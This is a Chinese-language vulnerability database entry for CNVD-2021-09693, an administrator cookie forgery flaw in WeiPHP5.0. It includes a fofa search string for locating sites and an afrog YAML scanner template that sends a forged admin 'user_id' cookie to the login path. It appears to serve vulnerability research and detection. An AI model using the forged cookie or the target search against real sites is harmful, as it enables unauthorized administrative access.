---
title: 'CNVD-2021-09693: WeiPHP5.0 任意用户Cookie伪造'
cve: ''
severity: 高危
type: ''
vendor: ''
product: WeiPHP5.0
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-09693.yaml
biupoc_url: https://poc.biu.life/ti/oVV8ir4zFhot20iSZ9PcoxlpTkEFdRKQPYkK9WYGT0NNHkpG4E5W95B_RheX4VEISS7tiG9W2swrLyEuSOSQr9ld-w1zUcDTXCYMXQ
references:
- https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/WeiPHP5.0%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7Cookie%E4%BC%AA%E9%80%A0%20CNVD-2021-09693.md
- https://peiqi.wgpsec.org/wiki/cms/WeiPHP/WeiPHP5.0%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7Cookie%E4%BC%AA%E9%80%A0%20CNVD-2021-09693.html
- https://avd.aliyun.com/detail?id=AVD-2021-897356
- https://cn-sec.com/archives/tag/weiphp
- https://github.com/SexyBeast233/SecBooks/blob/main/%E3%80%90%E6%96%87%E5%BA%93%E3%80%91peiqi%E6%96%87%E5%BA%93/PeiQi_Wiki/CMS%E6%BC%8F%E6%B4%9E/Weiphp/README.md
- https://cve.imfht.com/poc_detail/86bab7d8ea21726c1458e490c36c38d3e135d39f
- https://www.saury.net/897.html
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/_book/PeiQi_Wiki/CMS%E6%BC%8F%E6%B4%9E/Weiphp/Weiphp5.0%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7Cookie%E4%BC%AA%E9%80%A0%20CNVD-2021-09693.html
---

# CNVD-2021-09693: WeiPHP5.0 任意用户Cookie伪造

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oVV8ir4zFhot20iSZ9PcoxlpTkEFdRKQPYkK9WYGT0NNHkpG4E5W95B_RheX4VEISS7tiG9W2swrLyEuSOSQr9ld-w1zUcDTXCYMXQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WeiPHP5.0
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Weiphp5.0 存在管理员用户Cookie伪造，通过泄露的密钥数据，可利用加密方法来得到管理员的Cookiefofa: app="WeiPHP"

## PoC

```yaml
id: CNVD-2021-09693

info:
  name: WeiPHP5.0 任意用户Cookie伪造
  author: daffainfo
  severity: critical
  description: |-
    Weiphp5.0 存在管理员用户Cookie伪造，通过泄露的密钥数据，可利用加密方法来得到管理员的Cookie 
    fofa: app="WeiPHP"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/WeiPHP5.0%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7Cookie%E4%BC%AA%E9%80%A0%20CNVD-2021-09693.md
  tags: cnvd,cnvd2021,weephp
  created: 2021/09/23

rules:
  r0:
    request:
      method: GET
      path: /public/index.php/home/user/login/from/6/pbid/0
      headers:
        cookie: user_id=MDAwMDAwMDAwMLK2onQ
    expression: response.status == 200 && response.body.bcontains(b'客户端管理')
expression: r0()
```

独立文件：[`pocs/2025/2025_cnvd-2021-09693-weiphp5-0-任意用户cookie伪造.yaml`](../../pocs/2025/2025_cnvd-2021-09693-weiphp5-0-任意用户cookie伪造.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-09693.yaml
- https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/WeiPHP5.0%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7Cookie%E4%BC%AA%E9%80%A0%20CNVD-2021-09693.md
- https://peiqi.wgpsec.org/wiki/cms/WeiPHP/WeiPHP5.0%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7Cookie%E4%BC%AA%E9%80%A0%20CNVD-2021-09693.html
- https://avd.aliyun.com/detail?id=AVD-2021-897356
- https://cn-sec.com/archives/tag/weiphp
- https://github.com/SexyBeast233/SecBooks/blob/main/%E3%80%90%E6%96%87%E5%BA%93%E3%80%91peiqi%E6%96%87%E5%BA%93/PeiQi_Wiki/CMS%E6%BC%8F%E6%B4%9E/Weiphp/README.md
- https://cve.imfht.com/poc_detail/86bab7d8ea21726c1458e490c36c38d3e135d39f
- https://www.saury.net/897.html
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/_book/PeiQi_Wiki/CMS%E6%BC%8F%E6%B4%9E/Weiphp/Weiphp5.0%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7Cookie%E4%BC%AA%E9%80%A0%20CNVD-2021-09693.html
